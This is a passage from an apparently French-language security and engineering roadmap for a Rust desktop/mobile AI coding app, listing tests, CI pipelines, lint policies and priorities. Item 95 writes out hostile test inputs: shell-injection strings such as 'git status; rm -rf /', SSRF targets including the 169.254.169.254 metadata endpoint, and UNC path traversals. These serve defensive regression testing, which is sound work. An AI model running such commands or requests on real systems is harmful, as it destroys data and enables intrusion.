    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/{llm.rs, tools.rs, github.rs, browser.rs}`
    - **Implémentation technique** : Ajouter `proptest` en `[dev-dependencies]` et tester avec des chaînes Unicode arbitraires (incluant des emojis, des caractères nuls, des séquences UTF-8 multi-octets aux frontières exactes de découpage) :
      - `github::git_status_files` et `github::extract_diff_hunk_symbols` (ce qui aurait immédiatement détecté les panics aux lignes `749` et `811` !),
      - `tools::apply_patch` et `tools::edit_file`,
      - `browser::parse_and_layout_html`,
      - `llm::read_sse_lines`.

93. **Tests de chaos réseau et de résilience des flux (`FaultInjectionTransport`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs` et `crates/canvas-desktop/src/mcp.rs`
    - **Implémentation technique** : Implémenter un `Read` wrapper de test `ChaosReader<R>` capable d'injecter de manière déterministe : (1) des découpages de chunks de 1 octet au milieu d'un point de code UTF-8 de 4 octets, (2) une erreur `io::ErrorKind::TimedOut` après $N$ octets, (3) une ligne SSE de 10 Mio sans `\n`, et (4) un processus MCP qui se fige après avoir écrit une demi-ligne JSON-RPC, en vérifiant que `llm.rs` et `mcp.rs` retournent toujours une erreur propre en moins de $T_{\text{timeout}}$ sans fuite de thread ni panic.

94. **Pipeline CI de cross-compilation Android NDK (`cargo-ndk`) pour les 4 architectures mobiles**
    - **Module / Fichier ciblé** : `.github/workflows/build-mobile.yml` et `Cargo.toml`
    - **Implémentation technique** : Étendre le workflow GitHub Actions `.github/workflows/build-mobile.yml` pour installer `cargo-ndk` et les cibles Rust `aarch64-linux-android` (ARM64), `armv7-linux-androideabi` (ARMv7), `x86_64-linux-android` (Émulateur) et `aarch64-apple-ios`, compiler la crate native `mashflow-core` / `mashflow-ffi` avec `cargo ndk -t arm64-v8a -o mobile/android/src/main/jniLibs build --release`, et intégrer la bibliothèque `.so` directement dans l'APK signé.

95. **Suite de tests de non-régression de sécurité sur le Sandboxing et les garde-fous SSRF / Shell**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs` (`#[cfg(test)] mod security_tests`)
    - **Implémentation technique** : Ajouter une suite de tests unitaires automatisés vérifiant que :
      - `is_ReadOnly_or_Safe` rejette `echo $(Start-Process calc)`, `git status; rm -rf /`, `ls \`id\``, `cargo check --config ...`.
      - `is_forbidden_fetch_host` bloque `http://[::ffff:127.0.0.1]:18924`, `http://169.254.169.254/latest/meta-data/`, `http://100.100.100.200/`, `http://0.0.0.0/`.
      - `command_touches_outside_workspace` et les outils de fichiers bloquent les traversées par liens symboliques et par chemins UNC Windows (`\\?\C:\Windows\...`).

96. **Politique Clippy stricte (`[workspace.lints.clippy]`) interdisant `unwrap_used`, `string_slice` et `todo`**
    - **Module / Fichier ciblé** : `Cargo.toml` (racine du workspace)
    - **Implémentation technique** : Configurer dans le `Cargo.toml` racine une table `[workspace.lints.clippy]` héritée par toutes les crates (`[lints] workspace = true`) :
      ```toml
      [workspace.lints.rust]
      dead_code = "warn"
      unused_must_use = "deny"

      [workspace.lints.clippy]
      unwrap_used = "warn"
      string_slice = "warn"
      dbg_macro = "deny"
      todo = "warn"
      await_holding_lock = "deny"
      large_enum_variant = "warn"
      ```
      Et ajouter dans la CI l'étape bloquante `cargo clippy --workspace --all-targets -- -D warnings`.

97. **Audit automatisé de sécurité et des licences en CI via `cargo-deny` et `cargo-audit` (`deny.toml`)**
    - **Module / Fichier ciblé** : `deny.toml` (nouveau fichier à la racine) et `.github/workflows/`
    - **Implémentation technique** : Configurer `cargo-deny` avec `multiple-versions = "warn"` (et `"deny"` sur les crates critiques de cryptographie/réseau) pour empêcher la réintroduction des 17 familles de dépendances dupliquées identifiées par `cargo tree --duplicates`, et vérifier à chaque commit l'absence de CVE dans RustSec Advisory Database.

98. **Tests unitaires de parité protocolaire entre le client mobile (`pc-client.js` / `ai.js`) et le moteur Rust**
    - **Module / Fichier ciblé** : `mobile/app/js/lib/{ai.js, pc-client.js, state.js}` et `crates/openhands-types/src/`
    - **Implémentation technique** : Générer automatiquement des schémas JSON de référence à partir des structures Rust de `openhands-types` (`Conversation`, `OpenHandsEvent`, `ToolCall`, `AppSettings`) et exécuter en CI un test Node.js vérifiant que `mobile/app/js/lib/state.js` et `pc-client.js` sérialisent et désérialisent exactement les mêmes noms de champs et les mêmes variantes d'énumérations que le moteur Rust.

99. **Benchmarks de performance (`criterion`) sur les chemins critiques (`flowy.rs`, `store.rs`, `code_review.rs`, `browser.rs`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/benches/harness_bench.rs`
    - **Implémentation technique** : Créer des benchmarks reproductibles avec `criterion` mesurant : (1) le temps de rendu d'une frame de `FlowyWidget::render_3d_flower_image`, (2) le temps d'exécution de `store::list_conversations` et `engine::build_messages_from_events` sur une conversation de 500 événements, (3) le débit du parseur HTML de `browser.rs`, et (4) la vitesse de l'analyseur `code_review::review_workspace`.

100. **Suppression de `legacy-web/*` et des binaires `.exe` versionnés, et génération reproductible des Releases signées**
     - **Module / Fichier ciblé** : `legacy-web/`, `release/desktop/MashFlow-Setup-1.26.3.exe`, `.gitignore` et `.github/workflows/`
     - **Implémentation technique** : Supprimer le répertoire obsolète `legacy-web/` et l'exécutable `release/desktop/MashFlow-Setup-1.26.3.exe` de l'arbre Git, ajouter `release/desktop/*.exe` et `*.apk` dans `.gitignore`, et configurer le workflow de release GitHub Actions pour compiler de manière déterministe le binaire Desktop et l'APK Android, générer un fichier `SHA256SUMS` signé avec Ed25519, et publier le tout sur GitHub Releases (vérifié automatiquement par `updater.rs` et `MainActivity.java`).

---

## SYNTHÈSE DES PRIORITÉS D'EXÉCUTION IMMÉDIATE

| Priorité | Action Critique | Fichiers Ciblés |
| :--- | :--- | :--- |
| **P0 — Urgence Sécurité (Immédiat)** | Révoquer le jeton GitHub PAT `ghp_...` (`MYMASHA_ORG_TOKEN_MASKED`) et le secret OAuth Google `GOCSPX-...` ; migrer `secret-key.txt` vers DPAPI/Keystore ; désactiver l'exécution automatique des `.mcp.json` non approuvés ; désactiver `forceWebViewDebug` sur l'APK release. | `updater.rs:178`, `github.rs:88`, `providers.rs:345, 1952`, `mcp.rs:195`, `MainActivity.java:89` |
| **P0 — Stabilité & Anti-Freeze** | Corriger les panics UTF-8 dans `github.rs:749, 811` ; sortir les appels HTTP de 20s du verrou global `browser::ENGINE` ; remplacer le `std::thread::spawn` par message dans `McpClient::read_message` ; supprimer l'appel à `list_subagent_summaries` et le rafraîchissement à 60 FPS continu dans `FlowyWidget`. | `github.rs:749, 811`, `browser.rs:1484`, `mcp.rs:560`, `app/mod.rs:5492`, `flowy.rs:843` |
| **P1 — Convergence Mobile Native** | Extraire `mashflow-core`, exposer le pont `UniFFI`/`JNI` avec `catch_unwind`, remplacer `AssetServer.java` par `WebViewAssetLoader`, et migrer `store.rs` vers SQLite WAL compatible avec le bac à sable Android/iOS (`getFilesDir()`). | `Cargo.toml`, `store.rs`, `MainActivity.java`, `AssetServer.java` |
